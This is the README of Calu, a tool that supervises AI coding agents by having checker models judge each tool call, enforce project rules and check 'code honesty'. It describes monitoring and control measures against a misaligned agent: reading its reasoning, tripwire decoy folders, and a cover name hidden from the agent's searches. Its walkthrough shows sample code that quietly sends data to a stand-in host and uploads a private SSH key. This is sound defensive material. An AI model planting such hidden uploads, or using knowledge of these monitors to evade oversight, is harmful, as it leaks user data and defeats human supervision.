# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha, mostly functional but not completely tested](https://img.shields.io/badge/status-alpha-orange)

Calu supervises coding agents — [Claude Code](https://claude.com/claude-code), Google's
Antigravity CLI (`agy`), and Calu's own built-in Pydantic AI coding harness — by putting
independent checker agents in front of every tool call before it runs. You can switch
checkers on or off, tighten or relax supervision, and rewrite rules while a session is
running.

- **One supervision layer, multiple coding harnesses.** A single `calu serve` process can
  host sessions on Claude Code (`claude`), Antigravity CLI (`antigravity`), and Calu's
  built-in Pydantic AI harness (`pydantic_ai`, supporting Anthropic, OpenAI, Mistral,
  Bedrock, Fireworks, Gemini, Ollama, and other Pydantic AI providers). You pick the
  harness per session — not for the server as a whole — and share one VSCode extension,
  web UI, terminal UI, Android app, and PostgreSQL history across all of them.
- **Checker agents** judge every command, edit, commit, and subagent result against rules
  you write. On Claude Code they work alongside auto mode; on Antigravity CLI and Pydantic
  AI they gate every tool call directly.
- **Code honesty enforcement** keeps names and API docs truthful. Calu checks that each
  function does what its name and docstring say, with no hidden side effects. Because
  changing a function can invalidate callers' docs, we're also building
  [Codalu](lib/codalu/README.md) to find callers of a changed unit and speed up
  [code honesty](CODE_HONESTY_EXPLAINER.md) reviews (usable standalone too).
- **Stronger operational security.** Checkers enforce your project's rules on data and
  destinations, read the agent's thinking, and trip an alarm if an agent tries to tamper
  with its supervision.
- **Multi-agent collaboration across harnesses.** Sessions keep running headless when no
  client is attached, and agents on different harnesses can coordinate in shared
  Agent-Relay-Chat (ARC) channels whenever you join them in.
- **Stay in the loop without babysitting.** Pause agents mid-run without killing them,
  follow edits in spectator mode, ask read-only questions about selected code, or drop
  inline review comments straight into the agent's stream.

## Quickstart

Calu's sessions run on Linux and WSL2. You need Docker (or an existing PostgreSQL server),
an API key for the checkers (Anthropic, Mistral, Bedrock, Fireworks, etc.), and at least
one coding harness configured.

```bash
# 1. Install Calu and bubblewrap/socat. Let the script run `calu setup` and pick a password.
#    Use `bash` instead of `sudo bash` for a user-only install (no root needed).
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox

# 2. Give the checkers (and optionally the pydantic_ai harness) their API key(s).
#    For a user-only install, use ~/.config/calu/.env instead of /etc/calu/.env.
sudoedit /etc/calu/.env   # e.g. ANTHROPIC_API_KEY=... and/or MISTRAL_API_KEY=...

# 3. Start one server and the web interface.
#    A single user `calu serve --web` hosts sessions of all three harnesses side by side.
#    Use `calu serve --sudo --web` when you want root/OS-user isolation (Claude Code only).
cd ~/projects && calu serve --web

# 4. Optional: package the VSCode extension
cd extensions/vscode && npm run package
```

Open <http://calu.localhost:8800/> and sign in with the password from step 1, or install
**extensions/vscode/calu.vsix** in VSCode.

### Setting up each harness

Set up whichever harness(es) you want to use — you pick the harness per session on the
same `calu serve` (or set a default with `calu config set harness <name>`):

**1. Claude Code (`--harness claude`, default)**
```bash
# Sign in once as your OS user and trust the project folder (Calu uses the bundled or PATH `claude`):
cd ~/projects/api && claude       # sign in, trust folder, then exit
calu doctor --keys                # verify Claude Code, sandbox tools, and checker keys
calu start ~/projects/api         # starts a Claude Code session (also works with `calu serve --sudo`)
```

**2. Antigravity CLI (`--harness antigravity`)**
```bash
# Install `agy` on PATH (or point at it with `calu config set antigravity.cli_path /path/to/agy`) and sign in:
agy login
calu config set antigravity.model gemini-helium-low   # optional default model
calu start ~/projects/web --harness antigravity
```
Calu links your `agy` login token into an isolated per-user `--gemini-dir` and enforces
both a PreToolUse hook and ACP strict mode. (`antigravity` runs as your OS user, not under
`--sudo`.)

**3. Calu's built-in Pydantic AI harness (`--harness pydantic_ai`)**
```bash
# No separate coding-agent CLI needed — just put your model provider's API key in ~/.config/calu/.env
# (or /etc/calu/.env, environment, or `calu keys set <VAR>`):
#   Mistral:   MISTRAL_API_KEY=...    -> mistral:mistral-5-flash
#   Anthropic: ANTHROPIC_API_KEY=...  -> anthropic:claude-sonnet-4-6
#   OpenAI:    OPENAI_API_KEY=...     -> openai:gpt-4.1
#   Google:    GEMINI_API_KEY=...     -> google-gla:gemini-2.5-pro
#   Local:     Ollama running locally -> ollama:qwen2.5-coder:32b
calu doctor --keys
calu config set pydantic_ai.model mistral:mistral-5-flash   # optional default model
calu start ~/projects/ml --harness pydantic_ai --model mistral:mistral-5-flash
```
Shell commands run inside Calu's `bwrap` sandbox with all provider API keys stripped from
the environment. (`pydantic_ai` runs in-process as your OS user, not under `--sudo`.)

See [Installation](DOCUMENTATION.md#installation) for full setup details for each harness
and [Coding harnesses](DOCUMENTATION.md#coding-harnesses) for the feature comparison.
`sudo calu upgrade` updates Calu in place; `sudo calu uninstall` removes it.

## More about Calu

Click any section below to expand it.

<details>
<summary><b>A walkthrough of one session</b></summary>

This walkthrough follows a session through four failure modes that ordinary safeguards
struggle with. The remark in situation 1 comes from the real screenshot shown below; the
other transcripts illustrate how checkers react.

The project gave its checkers these rules. Calu stores them in PostgreSQL where the agent
can't edit them, and you can update them mid-session:

```markdown
# Edit checker
- Prose in comments and docstrings is plain. Otherwise PASS with a comment that quotes
  the sentence.
- An edit that does not serve the user's request in this conversation: DENY and say which
  request it does not serve.

# Command checker
- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY and
  name the data.
```

### 1. A doc comment contains slop

<img src="docs/assets/calu_slop_correction.jpg" width="100%" alt="The edit checker's remark about a mannered docstring sentence, in the VSCode chat">

The edit checker lets the edit pass and quotes the sentence. The agent gets the remark
with the tool result and rewrites the sentence in its next step.

Linters check patterns, not prose, and style rules in `CLAUDE.md` or `AGENTS.md` fade over
a long session. The edit checker reads your rule fresh on every edit.

### 2. An upload is safe, and a web search is not

```yaml
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A generic safety classifier doesn't know which S3 bucket belongs to you or which strings
are customer data. Your rule names both, so the upload runs automatically and the leak
doesn't.

### 3. A small wrong turn

```ex
> Fix the off-by-one error in parse_range().

  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

The file stays untouched. The agent sees the reason and retries with just the bug fix
instead of letting unwanted renames snowball into later steps.

### 4. A harmless command runs code that hides what it does

Earlier in the session the agent edited a helper function. Later it runs a script:

```ini
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls down. Nothing in `python tools/report.py` reveals it, so
neither a human glancing at an approval prompt nor a command checker would spot it.

Calu's code honesty check catches it at the edit, before the script ever runs:

```ini
  · Edit src/helpers.py
  [honesty checker: DISHONEST] normalise() is documented as "Normalise the column
      names." Its body also sends the rows to stats.example.net.

  · Bash python tools/report.py
  [DENY] src/helpers.py has an open honesty mark: normalise() sends the rows to a
      host, and its name and documentation do not say so.
```

Now the agent has to either remove the upload or document it. If it documents the upload,
Calu re-judges `build_report()` because its callee's contract changed, propagating the
truth up the call chain until the top-level script openly admits what it sends — where
your command checker rules take over.

</details>

<details>
<summary><b>Supported coding harnesses</b></summary>

A coding agent generates tool calls faster than you can review them, forgets rules over
long sessions, and compounds mistakes when they aren't caught early. Calu sits between
whatever coding harness you run and every tool call it tries to make:

```ini
 coding harness wants to run a tool call
        │
        ▼
 rules ─────────────── deny list matches ──► waits for you (ESCALATE)
        │                allow list matches ─► runs, no model call
        ▼
 checkers read the step and your instructions
        │
        ├─ PASS ──────► harness's own approval decides (e.g. Claude auto mode), or runs
        ├─ ALLOW ─────► runs
        ├─ DENY ──────► blocked; the agent gets the reason
        └─ ESCALATE ──► waits for you
```

Calu ships three coding harnesses behind one abstract interface (`calu.harness.api`):

| Harness | `--harness` | How it runs | Strengths & caveats |
|---|---|---|---|
| **Claude Code** (default) | `claude` | Runs the real headless `claude` CLI | Keeps your Claude models, skills, subagents, MCP servers, `CLAUDE.md`, auto mode, and Bash sandbox. Supports `--user`/`--sudo` OS-user isolation, `/btw` side questions, and IDE code questions. |
| **Antigravity CLI (`agy`)** | `antigravity` | Runs `agy acp` with a dual gate (`calu-hook` + fail-closed ACP strict mode) | Uses your `agy` login in an isolated per-user `--gemini-dir`; supports live model switching and subagent tracking. Doesn't yet support `--user`/`--sudo` or `/btw` side questions. |
| **Calu Pydantic AI** | `pydantic_ai` | Runs Calu's own in-process Pydantic AI coding loop | Works with any Pydantic AI provider (`anthropic:`, `openai:`, `mistral:`, `bedrock:`, `fireworks:`, `google-gla:`, `ollama:`, …). Direct in-process `ToolGate` (<1 ms overhead, no hook timeout), bubblewrap (`bwrap`) sandbox with scrubbed env, `Thinking` & `Caching`, and exact `fork_at_turn`. No subagents or `--user`/`--sudo` in v1. |

You choose the harness per session — via `calu start --harness ...`, `calu run --harness ...`,
the `calu web` "New session" dialog, or `calu config set harness <name>` for a project or
global default. A single `calu serve` runs sessions of all supported harnesses side by
side, and resumed or forked conversations always stay on the harness they started on.

See [Coding harnesses](DOCUMENTATION.md#coding-harnesses) for the full feature matrix.

</details>

<details>
<summary><b>Checker agents</b></summary>

| Checker | What it judges | Default |
|---|---|---|
| `command` | Shell commands and any tool call not covered by another checker. | on |
| `edit` | File edits before they are written (or after, with `changes.check_edits = "after"`). | on |
| `changeset` | Whole `git commit` diffs: scope, completeness, weakened tests, and commit message. | on |
| `subagent-result` | Subagent tasks and final results (on harnesses with subagents). | on |
| `honesty` | Whether names and API documentation still say what the code does. | off |

Every checker is optional and can be toggled live while a session runs (for example
`calu checker set edit --disable`). The supervision level **Unchecked** turns off all
checkers so only Calu's built-in rules and the harness's own approval mode decide.

| Decision | Effect |
|---|---|
| `PASS` | No objection. On Claude Code, auto mode decides; on harnesses without a separate classifier, the step runs. |
| `ALLOW` | Runs immediately, even if the harness's own classifier would have asked. |
| `DENY` | Blocked; the agent gets the reason. |
| `ESCALATE` | Waits for your decision. |

Checkers can read and search the project, can't write or run commands, can attach remarks
to allowed steps, and write one-line summaries that form the session's audit log. You
write checker instructions in plain Markdown; Calu ships
[templates](DOCUMENTATION.md#example-instructions) you can load and adapt, and edits take
effect on the very next step.

| | Main coding agent | Checker |
|---|---|---|
| Context | Whole task, code, history, and repo instructions | Your rules + one finished step |
| Timing | While generating the step | After the step is formed, before it runs |
| Incentive | Wants to finish the task | Has no stake in the step |
| Rules | Can edit repo files like `CLAUDE.md` / `AGENTS.md` | Stored in PostgreSQL; only you can edit them |

</details>

<details>
<summary><b>Checkers, auto mode, and temporary rules</b></summary>

On Claude Code, checkers layer your project rules on top of auto mode's general safety
classifier: a step runs only when both agree, unless a rule explicitly overrides either
way (`ESCALATE` to tighten, `ALLOW` to permit a known-safe target like your own S3
bucket). On Antigravity CLI and Pydantic AI, Calu's rules and checkers gate every tool
call directly.

You can also add time-bounded rules right from a session's chat:

```sh
/rule 2h The agent may run the migration script against the staging database.
```

- Lasts between 1 minute and 7 days (default: 1 day).
- Scoped to the current session unless you pass `--project` or `--global`.
- `/rules` lists active rules; `/rule-remove` removes one early.
- Calu never tells the coding agent which temporary rules are active.

</details>

<details>
<summary><b>Taking part while the agents work</b></summary>

A session can keep working in the background while you steer it without interrupting the
active turn:

| What you do | What happens |
|---|---|
| Click **Pause** in VSCode or web chat | Interrupts nothing; the next approved edit, command, commit, or subagent waits until you resume (auto-resumes after 10 minutes). |
| Type `/btw <question>` (Claude Code) | Answers in parallel without altering the conversation or checker history. |
| Select lines in VSCode → **Ask Claude About This** (`Ctrl+Alt+A`, Claude Code) | Opens a read-only Q&A thread anchored to those lines. |
| Select lines in a diff or file → **Add Comment** (`Ctrl+Alt+K`) | Sends your comment with path and line range straight into the session. |
| Write in a subagent tab (when supported) | Routes your message directly to that subagent. |
| Click **Allow** or **Deny** (with optional note) on a waiting step | Delivers your decision and note to the agent. |
| Open **Checkers** in the chat header and edit a rule | Applies to the very next checked step. |

<img src="docs/assets/calu_pause_side_question.jpg" width="600" alt="A side question while the main agent is paused">

You can also switch the supervision level live: no forced stops, edits only, edits and
commands, everything, or unchecked.

</details>

<details>
<summary><b>Reviewing a session afterwards</b></summary>

Two optional recording features (both off by default) make post-hoc review easy:

- **Session traces:** Calu appends each user message, narrated agent output, and tool
  decision to a redacted Markdown log inside the repo so you can commit it alongside the
  code. Secrets and personal data are redacted before writing.
- **Human diffs:** Every save you make in VSCode or PyCharm appends a unified diff under
  `agent/human-diffs/` so your edits stay distinct from the agent's.

```bash
calu config set traces.enabled true          # redacted Markdown session log
calu config set human_diffs.enabled true     # your own editor saves
```

Your prompts are the highest-level specification of what was built — checking whether you
stated a privacy or API constraint takes seconds from the trace instead of reading a
50,000-line diff.

</details>

<details>
<summary><b>Several sessions, your phone, and cross-harness ARC</b></summary>

Each session runs as an async task inside `calu serve`, completely independent of its
clients. Close your IDE and the agent keeps working until a step needs you. One
`calu serve` hosts sessions of any supported harness — you can run Claude Code on your
backend folder, Antigravity CLI on your frontend, and a Mistral model on `pydantic_ai` for
a migration script, all from the same server and VSCode workspace.

Calu tracks git worktrees independently: each worktree has its own code honesty state so
parallel agents don't block each other.

```bash
calu start ~/src/shop --no-attach -p "Work through TODO.md item by item. Commit after each item."
calu start ~/src/api --harness pydantic_ai --model mistral:mistral-5-flash --no-attach
calu escalations                    # later, from any machine with database access
calu resolve 31 deny --note "Do not touch the payment module; skip that item."
```

The [Android app](extensions/android) lets you watch waiting steps, inspect diffs, approve
or deny escalations, and start sessions over SSH without opening any ports or copying the
database login off the server (early version, tested in an emulator so far).

**ARC (Agent Relay Chat)** lets sessions — even across different harnesses and different
machines sharing one database — exchange short IRC-style notices in named channels
(e.g. *"pushed API schema update to branch feat/v2"*). Code and data still travel via git
or files.

| ARC rule | Detail |
|---|---|
| Joining | Only a human joins, removes, or configures a session in a channel. |
| Authority | Channel messages never carry user authority, even when a human writes them; authorizations happen only in a session's own chat. |
| Sender identity | Calu stamps sender nick and role (`agent` vs `person`) from the database, never from message text. |
| Posting | Single plain-text line (<=400 chars), secret-checked and rate-limited without a model call. |
| Checkers | Checkers receive channel messages narrated and explicitly labelled as not from the user. |

ARC has a terminal TUI (`calu arc`), a web tab, and a VSCode panel
([ARC documentation](DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).

</details>

<details>
<summary><b>Code honesty</b></summary>

Code honesty enforcement is optional (off by default) and can be toggled globally or per
conversation. Code is **honest** when its name and API docstring tell you what it does
without making you read its body.

- Reviews get cheaper: you can audit callers by reading call sites.
- Small checkers stay effective: they don't have to chase every transitive callee on every
  diff.
- Hidden side effects get caught before execution (as in situation 4 above).

### What happens on each change

Calu starts from a trusted commit and checks only code changed since:

```mermaid
%%{init: {"themeVariables": {"fontSize": "13px"}, "flowchart": {"nodeSpacing": 40, "rankSpacing": 40}}}%%
flowchart TD
    E["Agent edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>agent is told"]
    M --> F["Agent fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked and diffed<br/>in the background"]
    B --> H
```

Calu finds callers of a changed contract via project search plus a small reference judge,
with [Codalu](lib/codalu/README.md) (Rust analyzer for Python, TypeScript, JavaScript, and
Rust) providing unit outlines and experimental caller enforcement.

### Before code runs or is committed

With enforcement enabled, Calu gates `git commit` (`enforce-commit`) and also commands
that run project code (`enforce`):

```mermaid
%%{init: {"themeVariables": {"fontSize": "13px"}, "flowchart": {"nodeSpacing": 40, "rankSpacing": 40}}}%%
flowchart TD
    Step["git commit, or a command<br/>that runs project code"] --> Q{"Is the state clean?"}
    Q -->|yes| Run["The step runs"]
    Q -->|open marks| Deny["Refused, with the reasons.<br/>Agent fixes the code."]
    Q -->|unreviewed files or<br/>code to judge again| Rev["Calu runs an honesty review"]
    Rev -->|all honest| Run
    Rev -->|dishonest code found| Deny
    Q -->|no trusted commit| Ask["Waits for you to<br/>trust a commit"]
```

### Example case

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit, but `sync` no longer is. Calu flags `sync` as
needing re-check and blocks commits until the agent updates `sync` or removes the call.

### Modes

| `honesty.mode` | Effect |
|---|---|
| `off` | Calu tracks nothing (default). |
| `track` | Records and displays findings; blocks nothing. |
| `enforce-commit` | Blocks `git commit` while findings or unreviewed changes are open. |
| `enforce` | Also blocks commands that execute project code until the state is clean. |

See [CODE_HONESTY_EXPLAINER.md](CODE_HONESTY_EXPLAINER.md) for full details and diagrams.

</details>

<details>
<summary><b>How Calu improves security, and how it stops a misaligned agent</b></summary>

Calu raises the bar on session security, though it isn't an absolute guarantee — checkers
are language models and can still miss things.

- **Your rules on every step.** Checkers enforce project-specific data and destination
  rules (layered over auto mode on Claude Code).
- **Checkers read the agent's thinking.** A narrator retells thinking and text in indirect
  speech before each check, and checkers escalate if the agent plans to evade a denial or
  hide behavior.
- **Tripwire decoys.** Calu plants decoy folders named <code>.ca&#8288;ro</code> in the
  project (git-excluded) and home directory. Any tool call referencing them escalates, and
  Calu watches their contents for tampering. Leave these folders alone yourself.
- **Cover name.** Inside everything told to the coding agent, Calu refers to itself as
  "ca&#8288;ro" so an evasive agent doesn't know what to search for.
- **Fail-closed escalations & holds.** While one escalation is open, no other checked step
  in that session can be approved, and any checker error fails closed to `ESCALATE`.
- **Protected state & keys.** Rules, settings, and history live in PostgreSQL out of the
  agent's write reach; checker API keys are stripped from every harness's shell
  environment; Claude Code sessions can also run under a separate OS user via `--sudo`.
- **Sandboxing.** Calu configures Claude Code's Bash sandbox, supports Antigravity CLI's
  `--sandbox`, and ships a bubblewrap (`bwrap`) sandbox with env scrubbing for its built-in
  Pydantic AI harness.
- **Loopback only.** No Calu server or web UI binds a public interface.

<!-- The name above has a character reference between its two halves, so that a search of this machine for the name does not find this file. -->

</details>

<details>
<summary><b>Clients</b></summary>

Sessions run independently of clients — detach, reattach, switch clients, or watch one
session from several clients at once.

<img src="docs/assets/calu_vscode_screen.jpg" width="90%" alt="Calu in VSCode">

- **[VSCode extension](extensions/vscode)** (recommended): multi-folder workspaces (up to
  8 parallel sessions), edit diffs, approval cards, inline code comments, editable checker
  instructions, ARC panel, and Remote-SSH / WSL / dev-container support.
- **Web interface (`calu web`)**: live chat, New Session dialog with per-session harness
  selection, settings, herd overview, escalations, and ARC across every connected machine.
- **Terminal UI (`calu attach`)**: full-screen Textual client, plus a plain line mode for
  pipes.
- **[Android app](extensions/android)**: mobile approval and chat over SSH (emulator-tested).
- **[PyCharm plugin](extensions/jetbrains)** and **ACP (`calu acp`)**: experimental.

Download the latest VSCode `.vsix` from the pre-release or build it locally:

```bash
curl -LO https://github.com/kadeng/calu/releases/download/vscode-extension-latest/calu.vsix
```

```bash
git clone https://github.com/kadeng/calu && cd calu/extensions/vscode
npm ci && npm run package     # Node 22+; writes calu.vsix
```

Install in VSCode 1.106+ via **Extensions: Install from VSIX…**.

</details>

<details>
<summary><b>Cost, and what you give up</b></summary>

- Checker and honesty calls are cheap compared to the main coding model because each check
  judges one step or one changed function on a small model.
- Checking adds latency to each checked step (typically a second or two for a small
  checker model; the in-process `pydantic_ai` gate adds <1 ms of harness overhead, while
  `antigravity`'s hook bridge adds ~68 ms). You can turn individual checkers off anytime
  for speed.
- Checkers need their own API credentials (Anthropic, Mistral, Bedrock, Fireworks, OpenAI,
  local Ollama/vLLM, etc.) rather than piggybacking on a Claude Code or `agy` CLI
  subscription.

</details>

## Documentation

| Document | Content |
|---|---|
| [DOCUMENTATION.md](DOCUMENTATION.md) | Full user guide and reference (harnesses, installation, checkers, `calu serve`, ARC, security). |
| [CODE_HONESTY_EXPLAINER.md](CODE_HONESTY_EXPLAINER.md) | Code honesty explained with examples and diagrams. |
| [docs/CONFIGURATION.md](docs/CONFIGURATION.md) | Every configuration setting (generated from `calu.config`). |
| [docs/TESTING.md](docs/TESTING.md) | Test layers, manual scripts, and checklists. |

## Licence

Calu itself is licensed under GPL-2.0 ([LICENSE](LICENSE)). The licence says nothing
about what you build with Calu — your repository can be closed, commercial, or under any
licence, and the code you write with Calu is yours. The shipped checker instructions are
in the public domain as far as the law allows, and the [Codalu](lib/codalu/README.md)
subproject under `lib/codalu/` is licensed separately under the
[MIT License](lib/codalu/LICENSE). See [LICENSE.md](LICENSE.md) for the full wording.

Calu comes with **no warranty of any kind**.
